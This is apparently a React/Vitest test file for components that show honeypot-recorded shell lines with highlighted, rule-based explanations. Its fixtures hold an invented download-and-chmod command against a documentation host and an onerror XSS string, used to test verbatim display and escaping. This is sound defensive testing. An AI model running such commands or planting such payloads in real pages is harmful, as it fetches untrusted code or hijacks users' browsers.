// @vitest-environment jsdom
import { cleanup, render } from '@testing-library/react'
import { afterEach, beforeEach, expect, it, vi } from 'vitest'
import {
  ReadingDetail,
  ReadingLine,
  RecordedLine,
  RecordedValue,
} from './LineReading'
import type { LineReading } from '#/data/types'

const chosen = vi.hoisted(() => ({ palette: 'verbatim' }))
vi.mock('#/lib/prefs', () => ({ usePreferences: () => chosen }))

beforeEach(() => {
  chosen.palette = 'verbatim'
})
afterEach(cleanup)

// Documentation addresses and an invented command: no captured data.
const line = 'cd /tmp; wget http://192.0.2.7/x; chmod +x x'
const reading: LineReading = {
  clauses: [
    {
      text: 'Fetches a file from 192.0.2.7.',
      rule: 'cowrie.command.fetch',
      fields: ['honeypot.input'],
      start: 9,
      end: 32,
    },
    {
      text: 'Makes a file executable.',
      rule: 'cowrie.command.chmod',
      fields: ['honeypot.input'],
      start: 34,
      end: 44,
    },
  ],
}

it('keeps every recorded character and marks only what the reading quotes', () => {
  const { container } = render(<RecordedLine text={line} reading={reading} />)
  expect(container.textContent).toBe(line)
  expect(
    [...container.querySelectorAll('mark')].map((m) => m.textContent),
  ).toEqual(['wget http://192.0.2.7/x', 'chmod +x x'])
})

it('sets recorded text as text, never as markup or a link', () => {
  const hostile =
    '<img src=x onerror=alert(1)> http://192.0.2.7/ <a href="/x">x</a>'
  const { container } = render(
    <RecordedLine
      text={hostile}
      reading={{
        clauses: [
          { text: 'A request.', rule: 'r', fields: ['f'], start: 0, end: 28 },
        ],
      }}
    />,
  )
  expect(container.textContent).toBe(hostile)
  expect(container.querySelector('img, a, script')).toBeNull()
})

it('leaves a span unmarked when it does not fit the text', () => {
  const off: LineReading = {
    clauses: [
      { text: 'One.', rule: 'r', fields: ['f'], start: 3, end: 400 },
      { text: 'Two.', rule: 'r', fields: ['f'], start: 5, end: 2 },
      { text: 'Three.', rule: 'r', fields: ['f'] },
    ],
  }
  const { container } = render(<RecordedLine text={line} reading={off} />)
  expect(container.textContent).toBe(line)
  expect(container.querySelector('mark')).toBeNull()
})

it('shows the sentences of the backend, unchanged, under the line', () => {
  const { container } = render(<ReadingLine reading={reading} />)
  expect(container.textContent).toBe(
    'Fetches a file from 192.0.2.7. Makes a file executable.',
  )
})

it('names the rule and the fields of every sentence on the event page', () => {
  const { container } = render(<ReadingDetail reading={reading} />)
  expect(container.textContent).toContain('cowrie.command.fetch')
  expect(container.textContent).toContain('cowrie.command.chmod')
  expect(container.textContent).toContain('honeypot.input')
})

it('has no reading where no rule matched, and says so on the event page', () => {
  expect(
    render(<ReadingLine reading={undefined} />).container.textContent,
  ).toBe('')
  expect(
    render(<ReadingDetail reading={undefined} />).container.textContent,
  ).toContain('no rule covers this line')
})

it('changes nothing for a reader who has not chosen the new look', () => {
  chosen.palette = 'claude'
  const recorded = render(<RecordedLine text={line} reading={reading} />)
  expect(recorded.container.textContent).toBe(line)
  expect(recorded.container.querySelector('mark')).toBeNull()
  expect(render(<ReadingLine reading={reading} />).container.textContent).toBe(
    '',
  )
  expect(
    render(<ReadingDetail reading={reading} />).container.textContent,
  ).toBe('')
  expect(
    render(<ReadingDetail reading={undefined} />).container.textContent,
  ).toBe('')
})

it('sets the recorded line on tape in the new look, and leaves it as code text for everybody else', () => {
  const tape = render(<RecordedLine text={line} reading={undefined} />)
  // Astryx Code is the piece of tape; the theme paints it.
  expect(tape.container.querySelector('code')?.textContent).toBe(line)
  cleanup()
  chosen.palette = 'cloud'
  const plain = render(<RecordedLine text={line} reading={reading} />)
  expect(plain.container.querySelector('code')).toBeNull()
  expect(plain.container.textContent).toBe(line)
})

it('numbers the marked parts and the sentences alike, from the number it is given', () => {
  const { container } = render(
    <>
      <RecordedLine text={line} reading={reading} tie={4} />
      <ReadingLine reading={reading} tie={4} />
    </>,
  )
  const marks = [...container.querySelectorAll('mark')].map(
    (m) => m.textContent,
  )
  // In the line: quoted part, its number, quoted part, its number.
  expect(marks.slice(0, 4)).toEqual([
    line.slice(9, 32),
    '4',
    line.slice(34, 44),
    '5',
  ])
  // Under it: the same numbers before the sentences.
  expect(marks.slice(4)).toEqual(['4', '5'])
})

it('gives a sentence no number when it quotes no part of the line', () => {
  const whole: LineReading = {
    clauses: [
      { text: 'Opened a connection.', rule: 'net.connect', fields: [] },
    ],
  }
  const { container } = render(
    <>
      <RecordedLine text="connect" reading={whole} tie={1} />
      <ReadingDetail reading={whole} />
    </>,
  )
  expect(container.querySelectorAll('mark')).toHaveLength(0)
})

it('numbers a command that is quoted as a whole, and marks nothing in it', () => {
  // The first sentence is about `uname -a` as a whole; the second turns on
  // the file that is started.
  const text = 'cmd: uname -a; ./x'
  const chain: LineReading = {
    clauses: [
      {
        text: 'Asks for the system name and kernel version.',
        rule: 'shell.system-info',
        fields: ['honeypot.input'],
        start: 5,
        end: 13,
        whole_command: true,
      },
      {
        text: 'Starts ./x.',
        rule: 'shell.run',
        fields: ['honeypot.input'],
        start: 15,
        end: 18,
      },
    ],
  }
  const numbered = render(<RecordedLine text={text} reading={chain} tie={3} />)
  // The marker is on the decisive part only; both commands have a number.
  expect(
    [...numbered.container.querySelectorAll('mark')].map((m) => m.textContent),
  ).toEqual(['3', './x', '4'])
  // No character of ours stands between theirs: the numbers are elements
  // that are neither selected (so not copied) nor read out, and no space is
  // added for them.
  const ties = [
    ...numbered.container.querySelectorAll('code mark[aria-hidden="true"]'),
  ]
  expect(ties.map((t) => t.textContent)).toEqual(['3', '4'])
  expect(ties.every((t) => t.className.includes('select-none'))).toBe(true)
  for (const t of ties) t.remove()
  expect(numbered.container.querySelector('code')?.textContent).toBe(text)
  cleanup()
  // Where no numbers are shown (a row of a list), the whole command is
  // simply their words.
  const plain = render(<RecordedLine text={text} reading={chain} />)
  expect(
    [...plain.container.querySelectorAll('mark')].map((m) => m.textContent),
  ).toEqual(['./x'])
  expect(plain.container.querySelector('code')?.textContent).toBe(text)
})

it('keeps a placeholder dash off the tape: it is ours, not a recorded line', () => {
  const { container } = render(<RecordedLine text="—" reading={undefined} />)
  expect(container.querySelector('code')).toBeNull()
  expect(container.textContent).toBe('—')
})

it('links the line on the tape when it leads somewhere', () => {
  const { container } = render(
    <RecordedLine text={line} reading={reading} href="/events/abc" />,
  )
  // The link stands around the tape, so the tape keeps its own face and ink.
  const link = container.querySelector('a')
  expect(link?.getAttribute('href')).toBe('/events/abc')
  expect(link?.querySelector('code')?.textContent).toBe(line)
})

it('shows one recorded value whole on tape, or as one line of code text', () => {
  const tape = render(<RecordedValue>{'admin'}</RecordedValue>)
  expect(tape.container.querySelector('code')?.textContent).toBe('admin')
  cleanup()
  chosen.palette = 'cloud'
  const plain = render(<RecordedValue>{'admin'}</RecordedValue>)
  expect(plain.container.querySelector('code')).toBeNull()
  expect(plain.container.textContent).toBe('admin')
})
